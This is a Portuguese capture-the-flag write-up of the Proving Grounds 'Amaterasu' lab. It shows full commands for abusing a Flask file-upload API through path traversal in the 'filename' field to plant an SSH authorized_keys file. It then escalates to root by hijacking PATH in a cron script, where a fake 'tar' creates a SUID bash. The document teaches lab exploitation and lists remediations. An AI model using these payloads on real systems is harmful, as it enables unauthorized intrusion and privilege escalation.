---
tags: [pentest, ctf, writeup, "proving-grounds", "flask-api"]
alvo: "192.168.159.249"
hostname: "fedora"
plataforma: "Proving Grounds (Amaterasu)"
servico: "Flask REST API (file server) + vsftpd + SSH"
cve: ""
nivel: "Easy/Medium"
status: "rooted"
data: "2026-08-20"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Amaterasu (192.168.159.249)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `id_rsa_alfredo` (chave privada injetada via upload), `nmap_detailed.txt` (scan completo de portas/versões).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 21 FTP (anon, pouco útil), 25022 SSH, 33414 Flask REST API, 40080 Apache (fachada)
  → /help revela endpoints → /file-list?dir= permite listar qualquer diretório (sem restrição)
    → /home/alfredo/.ssh listado → alvo de SSH key injection identificado
      → /file-upload exige campos "file" + "filename" → "filename" vulnerável a path traversal
        → upload da chave pública como ../../home/alfredo/.ssh/authorized_keys → SSH como alfredo → local.txt
          → /etc/crontab: root roda backup-flask.sh a cada minuto, script prepende dir gravável ao PATH antes de chamar "tar"
            → PATH hijack: "tar" falso em /home/alfredo/restapi → SUID bash → root (proof.txt)
```

**Resumo executivo (2-3 linhas):** Uma API Flask de "file server" expõe listagem arbitrária de diretórios (`/file-list`) e upload de arquivo com nome de destino controlável pelo cliente (`/file-upload`), permitindo escrever diretamente em `authorized_keys` de outro usuário via path traversal. O privesc veio de um cron root que exporta um `PATH` inseguro (prependendo um diretório gravável pelo usuário comprometido) antes de invocar `tar`, permitindo sequestro do binário.

---

## Como pensar neste alvo

- **Observação inicial:** portas fora do padrão (`25022` para SSH, `33414` e `40080` para HTTP) — sinal de ambiente customizado tipo Proving Grounds, não confiar em serviços "padrão" nessas portas.
- **Restrição:** a porta 40080 (Apache) servia apenas uma página estática de tutorial Mozilla — claramente um chamariz/distração, sem qualquer vetor real.
- **Pergunta ofensiva:** "o Werkzeug/Flask na 33414 devolve 404 na raiz — isso é uma aplicação real com rotas específicas ou só um servidor de dev mal configurado?" Testado com `/help`, padrão comum em APIs REST auto-documentadas.
- **Hipótese:** o endpoint `/file-list?dir=X` aceitando qualquer diretório sugeria ausência total de sandboxing — testado diretamente contra `/home` e `/home/alfredo/.ssh` sem qualquer bypass necessário.
- **Teste → resultado:** `.ssh` do usuário `alfredo` continha só `id_rsa`/`id_rsa.pub` — sem `authorized_keys` ainda, ou seja, criar esse arquivo via upload destravaria SSH direto.
- **Observação 2:** `/file-upload` inicialmente rejeitava com mensagens de erro diferentes dependendo dos campos enviados (`"No file part"` vs `"No filename part"`) — indício de que o endpoint espera **dois campos multipart distintos** (conteúdo + nome), não um único campo padrão.
- **Observação 3:** uma vez descoberto que o campo `filename` definia o nome final do arquivo, testar `../` nesse campo era o próximo passo óbvio — funcionou de primeira, sem qualquer bloqueio de extensão ou sanitização.
- **Observação 4 (pós-shell):** `/etc/crontab` mostrou root executando `backup-flask.sh` a cada minuto; o script exporta `PATH` incluindo `/home/alfredo/restapi` **antes** dos diretórios padrão do sistema — clássico PATH hijack, já que esse diretório pertence ao usuário alfredo.

---

## Conceitos para iniciante total

### Path traversal em nome de arquivo de upload

- **O que é:** uma falha onde a aplicação usa um valor fornecido pelo cliente (o nome do arquivo) para montar o caminho final de gravação no disco, sem normalizar ou restringir esse valor a um diretório de destino.
- **Por que o bug existe:** o backend provavelmente faz algo como `open(BASE_DIR + filename, "wb")` sem chamar `secure_filename()` (utilitário do Werkzeug/Flask que existe justamente para isso) ou sem checar se o caminho final ainda está dentro de `BASE_DIR`.
- **Efeito prático:** o atacante controla `filename=../../home/alfredo/.ssh/authorized_keys` e escreve fora do diretório de upload pretendido, sobrescrevendo/criando arquivos sensíveis com o conteúdo enviado.
- **Analogia:** é como entregar uma encomenda numa portaria dizendo "entregue no apartamento X" — se a portaria aceita qualquer número de apartamento sem checar se o morador autorizou, você pode "entregar" (escrever) onde quiser no prédio.

### PATH hijacking em cron job root

- **O que é:** uma falha onde um script executado com privilégios elevados (aqui, via cron como root) modifica a variável de ambiente `PATH` para incluir um diretório controlado por um usuário sem privilégios, antes de invocar um binário pelo nome (sem caminho absoluto).
- **Por que o bug existe:** o script faz `export PATH="/home/alfredo/restapi:$PATH"` e depois chama apenas `tar` (não `/usr/bin/tar`) — o shell resolve `tar` procurando em cada diretório do `PATH`, na ordem, e para no primeiro executável encontrado com esse nome.
- **Efeito prático:** o atacante cria um arquivo executável chamado `tar` dentro do diretório gravável que foi prepended ao PATH; na próxima execução do cron (root), esse arquivo malicioso roda com privilégios de root em vez do `tar` real.
- **Analogia:** é como se a lista telefônica da empresa fosse consultada começando pela sua própria agenda pessoal — se você colocar um contato falso com o mesmo nome de alguém importante, a ligação vai parar com você antes de chegar à pessoa certa.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.159.249` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (interno) | `fedora` (revelado só após shell) |
| Ferramentas usadas | `nmap, curl, ssh, ssh-keygen` |
| Wordlists | não foi necessário nenhuma (sem cracking de hash nesta máquina) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.159.249
```

**Saída obtida:**

```
PORT      STATE SERVICE
21/tcp    open  ftp
25022/tcp open  unknown
33414/tcp open  unknown
40080/tcp open  unknown
```

**O que observar:** apenas FTP na porta padrão; as outras três portas são todas atípicas (`25022`, `33414`, `40080`), típico de ambiente de laboratório onde os serviços reais foram movidos para portas altas para dificultar suposições automáticas.

**Decisão tomada:** seguir para versão detalhada nas 4 portas encontradas.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p21,25022,33414,40080 -sC -sV -oN /tmp/nmap_192.168.159.249.txt 192.168.159.249
```

**Saída obtida:**

```
PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
25022/tcp open  ssh     OpenSSH 8.6 (protocol 2.0)
33414/tcp open  http    Werkzeug httpd 2.2.3 (Python 3.9.13)
|_http-title: 404 Not Found
40080/tcp open  http    Apache httpd 2.4.53 ((Fedora))
|_http-title: My test page
```

**O que observar:**
- Porta 21: vsftpd com **anônimo habilitado** — sempre testar primeiro.
- Porta 25022: SSH real, mas alvo direto só depois de conseguir credencial/chave.
- Porta 33414: **Werkzeug** (servidor de desenvolvimento Flask) devolvendo 404 na raiz — indica app Python real com rotas específicas, não front-end estático.
- Porta 40080: Apache/Fedora com título genérico "My test page" — suspeito de ser distração.

**Decisão tomada:** investigar as duas portas HTTP em paralelo antes de aprofundar no FTP.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** confirmar se a porta 40080 é realmente uma distração e mapear as rotas da API Flask na 33414.

**Checagem da porta 40080 (Apache):**

```bash
curl -s http://192.168.159.249:40080/ | head -30
```

**Saída obtida:** página estática do tutorial oficial da Mozilla ("Mozilla is cool" / firefox-icon.png) — sem qualquer lógica de aplicação, sem formulários, sem pistas. **Confirmado como distração**, abandonado sem gastar tempo com ferox nessa porta.

**Checagem da porta 33414 (Flask):**

```bash
curl -s http://192.168.159.249:33414/info
curl -s http://192.168.159.249:33414/help
```

**Saída obtida:**

```json
["Python File Server REST API v2.5","Author: Alfredo Moroder","GET /help = List of the commands"]

["GET /info : General Info","GET /help : This listing","GET /file-list?dir=/tmp : List of the files","POST /file-upload : Upload files"]
```

**O que observar:** a própria API se autodocumenta — sem necessidade de gobuster/ferox, os três endpoints reais (`/info`, `/file-list`, `/file-upload`) já estão listados. O nome do autor (`Alfredo Moroder`) é um forte indício de que existe um usuário `alfredo` no sistema — confirmado logo a seguir.

**Decisão tomada:** testar `/file-list` diretamente contra diretórios sensíveis, já que o parâmetro `dir` aceita qualquer caminho sem prefixo fixo aparente.

```bash
curl -s "http://192.168.159.249:33414/file-list?dir=/home"
curl -s "http://192.168.159.249:33414/file-list?dir=/home/alfredo"
curl -s "http://192.168.159.249:33414/file-list?dir=/home/alfredo/.ssh"
```

**Saída obtida:**

```json
["alfredo"]
[".bash_logout",".bash_profile",".bashrc","local.txt",".ssh","restapi",".bash_history"]
["id_rsa","id_rsa.pub"]
```

**O que observar:** confirmado usuário `alfredo`, flag `local.txt` visível (mas não legível — `/file-list` só lista, não lê conteúdo), e o diretório `.ssh` **sem `authorized_keys`** — ou seja, criar esse arquivo destrava login SSH direto, sem precisar quebrar nenhuma senha.

---

## Fase 3 — Exploração / Foothold

### Tentativa inicial de upload (descobrindo o formato esperado)

```bash
curl -s -X POST http://192.168.159.249:33414/file-upload
```

**Saída obtida:** `{"message":"No file part in the request"}`

**Testando com campo `file` isolado:**

```bash
ssh-keygen -t rsa -b 2048 -f id_rsa -N "" -q
cp id_rsa.pub id_rsa.txt
curl -s -X POST -F "file=@id_rsa.txt" http://192.168.159.249:33414/file-upload
```

**Saída obtida:** `{"message":"No filename part in the request"}`

**O que observar:** a mensagem mudou de "No file part" para "No filename part" — evidência de que o backend acessa dois campos distintos do form (`request.files['file']` para o conteúdo e provavelmente `request.form['filename']` para o nome de destino), não o comportamento padrão de upload Flask (que normalmente pegaria o nome do próprio arquivo multipart).

### Upload bem-sucedido com o campo correto

```bash
curl -s -X POST -F "file=@id_rsa.txt" -F "filename=id_rsa.txt" http://192.168.159.249:33414/file-upload
```

**Saída obtida:** `{"message":"File successfully uploaded"}`

**Localizando onde o arquivo foi salvo:**

```bash
curl -s "http://192.168.159.249:33414/file-list?dir=/tmp"
```

**Saída obtida (trecho):** `["id_rsa.txt", ...]` — confirmado: sem um `filename` com traversal, o upload sempre cai em `/tmp`, fora de alcance útil.

### Path traversal no campo `filename`

**Hipótese/Objetivo:** já que `filename` define o nome final do arquivo e o destino-base parece ser `/tmp`, testar `../` para escapar até `/home/alfredo/.ssh/`.

```bash
curl -s -X POST -F "file=@id_rsa.txt" \
  -F "filename=../../home/alfredo/.ssh/authorized_keys" \
  http://192.168.159.249:33414/file-upload
```

**Explicação do argumento passado:** `filename=../../home/alfredo/.ssh/authorized_keys` faz o backend concatenar esse valor ao diretório base de upload (`/tmp`), resultando em `/tmp/../../home/alfredo/.ssh/authorized_keys` → resolvido pelo sistema de arquivos como `/home/alfredo/.ssh/authorized_keys`. O conteúdo enviado (`id_rsa.txt`, que é na verdade nossa chave **pública**) vira o `authorized_keys` do alfredo.

**Saída obtida:** `{"message":"File successfully uploaded"}`

**Confirmação:**

```bash
curl -s "http://192.168.159.249:33414/file-list?dir=/home/alfredo/.ssh"
```

```json
["id_rsa","id_rsa.pub","authorized_keys"]
```

**Decisão tomada:** arquivo `authorized_keys` criado com sucesso — tentar SSH imediatamente com a chave privada correspondente.

### Acesso via SSH

```bash
chmod 600 id_rsa
ssh -p 25022 -i id_rsa alfredo@192.168.159.249 "id && hostname && cat local.txt"
```

**Saída obtida:**

```
uid=1000(alfredo) gid=1000(alfredo) groups=1000(alfredo)
fedora
8cfdeebca3f5730fc386768e57e664d3
```

**Flag de usuário:** `8cfdeebca3f5730fc386768e57e664d3`

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato pós-shell:**

```bash
cat /etc/crontab
sudo -l
find / -name 'backup-flask.sh' 2>/dev/null -exec cat {} \;
```

**Saída obtida:**

```
*/1 * * * * root /usr/local/bin/backup-flask.sh
```

```
sudo: a password is required
```

```bash
#!/bin/sh
export PATH="/home/alfredo/restapi:$PATH"
cd /home/alfredo/restapi
tar czf /tmp/flask.tar.gz *
```

**O que observar:**
- `sudo -l` não deu nada (senha exigida) — vetor descartado rapidamente.
- O cron root roda `backup-flask.sh` a cada minuto (`*/1 * * * *`).
- O script exporta `PATH` com `/home/alfredo/restapi` **na frente** de tudo, e depois chama `tar` (sem caminho absoluto) dentro desse mesmo diretório.

**Checagem de permissões no diretório-chave:**

```bash
ls -la /home/alfredo/restapi
```

```
drwxr-xr-x. 3 alfredo alfredo   54 Mar 28  2023 .
-rw-r--r--. 1 alfredo alfredo  198 Mar 28  2023 app.py
-rw-r--r--. 1 alfredo alfredo 2509 Mar 28  2023 main.py
drwxr-xr-x. 2 alfredo alfredo   32 Mar 28  2023 __pycache__
```

**Decisão tomada:** o diretório é de propriedade do próprio `alfredo` (usuário já comprometido) — vetor de PATH hijack confirmado e imediatamente explorável.

---

## Fase 5 — Escalação de Privilégios

**Vetor de privesc identificado:** PATH hijack — criar um binário falso chamado `tar` dentro de `/home/alfredo/restapi`, que será executado como root na próxima passada do cron (até 60s de espera).

**O que fazer:**

```bash
cat > /home/alfredo/restapi/tar <<'EOF'
#!/bin/bash
cp /bin/bash /home/alfredo/restapi/rootbash
chmod 4755 /home/alfredo/restapi/rootbash
EOF
chmod +x /home/alfredo/restapi/tar
sleep 65
ls -la /home/alfredo/restapi/rootbash
```

**Saída obtida:**

```
-rwsr-xr-x 1 root root 1390080 Aug 20 10:49 /home/alfredo/restapi/rootbash
```

**Confirmação de root:**

```bash
/home/alfredo/restapi/rootbash -p -c 'id; hostname; cat /root/proof.txt'
```

**Saída obtida:**

```
uid=1000(alfredo) gid=1000(alfredo) euid=0(root) groups=1000(alfredo)
fedora
c70f6b1aedc8269e8b4264640c9b5db9
```

**Flag de root:** `c70f6b1aedc8269e8b4264640c9b5db9`

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina — alternativa didática.**

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Proxy → Intercept → capturar o POST para `/file-upload`
3. Enviar para Repeater (Ctrl+R)
4. Editar o campo `filename` no corpo multipart para `../../home/alfredo/.ssh/authorized_keys`
5. Indicador de sucesso: resposta `{"message":"File successfully uploaded"}` seguido de confirmação via `/file-list`

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s -X POST -F "file=@id_rsa.txt" \
  -F "filename=../../home/alfredo/.ssh/authorized_keys" \
  http://192.168.159.249:33414/file-upload
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Upload retornava `"No file part in the request"` mesmo enviando `-F file=@arquivo` | Backend também exige um campo `filename` separado | Adicionado `-F "filename=..."` junto do `-F "file=@..."` |
| Upload aceito mas arquivo não aparecia em nenhum diretório esperado | Destino-base real é `/tmp`, não o diretório atual da API | Listado `/tmp` via `/file-list` para confirmar onde o upload cai por padrão |
| SUID bash em `/tmp/rootbash` não elevava privilégio (`euid` continuava 1000) | `/tmp` montado com opção `nosuid` (`tmpfs ... nosuid`) | Recriado o binário SUID em `/home/alfredo/restapi` (partição raiz, sem `nosuid`) |
| Sessão FTP anônima travava em `ls -la` (LIST) | Timeout em modo passivo/ativo por trás de firewall/NAT do lab | Abandonado FTP como vetor — não era necessário, foco na API Flask |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Listagem arbitrária de diretório (`/file-list?dir=`) | Parâmetro `dir` usado diretamente sem whitelist nem chroot/jail | Restringir a um diretório base fixo, validar com `os.path.realpath()` + checagem de prefixo |
| Path traversal em upload (`/file-upload`, campo `filename`) | Nome de arquivo fornecido pelo cliente concatenado direto ao caminho de gravação, sem `secure_filename()` | Usar `werkzeug.utils.secure_filename()` e validar que o caminho final resolvido continua dentro do diretório de upload permitido |
| `authorized_keys` sobrescrevível por qualquer processo com permissão de escrita no `.ssh` | Diretório `.ssh` do usuário gravável pela própria API rodando como aquele usuário | Rodar o serviço de upload com usuário dedicado sem acesso a `$HOME` de outras contas; nunca expor upload arbitrário com permissões de usuário interativo |
| PATH hijack no cron root (`backup-flask.sh`) | Script prepend um diretório gravável por usuário não-root ao `PATH` antes de invocar `tar` sem caminho absoluto | Usar caminho absoluto (`/usr/bin/tar`) e nunca modificar `PATH` com diretórios graváveis por usuários não confiáveis em scripts root |
| SUID em `/tmp` mitigado só por acaso (`nosuid`) | Mount options da distro, não uma correção intencional da aplicação | Não depender de `nosuid` como única defesa — o hijack do `tar` já é o problema raiz a corrigir |

---

## Glossário

- **Path traversal** — técnica de usar `../` para sair do diretório pretendido e acessar/escrever arquivos fora do escopo esperado.
- **`secure_filename()`** — função utilitária do Werkzeug/Flask que sanitiza nomes de arquivo enviados por upload, removendo caracteres de traversal.
- **`authorized_keys`** — arquivo do SSH que lista chaves públicas autorizadas a autenticar sem senha para um usuário; qualquer processo com permissão de escrita nele pode conceder acesso SSH.
- **PATH hijacking** — técnica de manipular a variável de ambiente `PATH` para que um binário malicioso com o mesmo nome de um binário legítimo seja executado no lugar dele.
- **`nosuid`** — opção de montagem de filesystem que ignora bits SUID/SGID em binários armazenados naquele ponto de montagem (comum em `/tmp` como `tmpfs`).
- **SUID** — bit que faz um binário executar com as permissões do dono (frequentemente root).
- **Cron** — agendador de tarefas do Unix; entradas em `/etc/crontab` rodando como root são alvo comum de privesc quando mal configuradas.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] FTP anônimo checado (baixa prioridade, sem vetor útil)
- [x] Endpoints da API mapeados via autodocumentação (`/help`), sem necessidade de ferox
- [x] `/file-list` testado contra diretórios sensíveis antes de qualquer exploit
- [x] Formato de upload descoberto por iteração das mensagens de erro
- [x] Path traversal confirmado no alvo antes de assumir sucesso
- [x] Chave SSH gerada localmente, nunca reaproveitada de outra máquina
- [x] `sudo -l` e `/etc/crontab` checados imediatamente pós-shell
- [x] Causa do SUID "não funcionar" investigada (`mount | grep nosuid`) em vez de reinsistir cegamente
- [x] Flags localizadas e conteúdo lido integralmente
- [x] Artefatos (chave privada, nmap) salvos em `Artefatos/`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas (21,25022,33414,40080) → nmap versões (Flask/Werkzeug em 33414)
  → /help lista endpoints → /file-list?dir=/home/alfredo/.ssh (sem authorized_keys ainda)
    → /file-upload requer campos file+filename → filename vulnerável a path traversal
      → upload de id_rsa.pub como ../../home/alfredo/.ssh/authorized_keys → SSH alfredo → local.txt
        → /etc/crontab: backup-flask.sh root, PATH prepend /home/alfredo/restapi antes de "tar"
          → tar falso (PATH hijack) → SUID bash (fora de /tmp, que é nosuid) → root → proof.txt
```
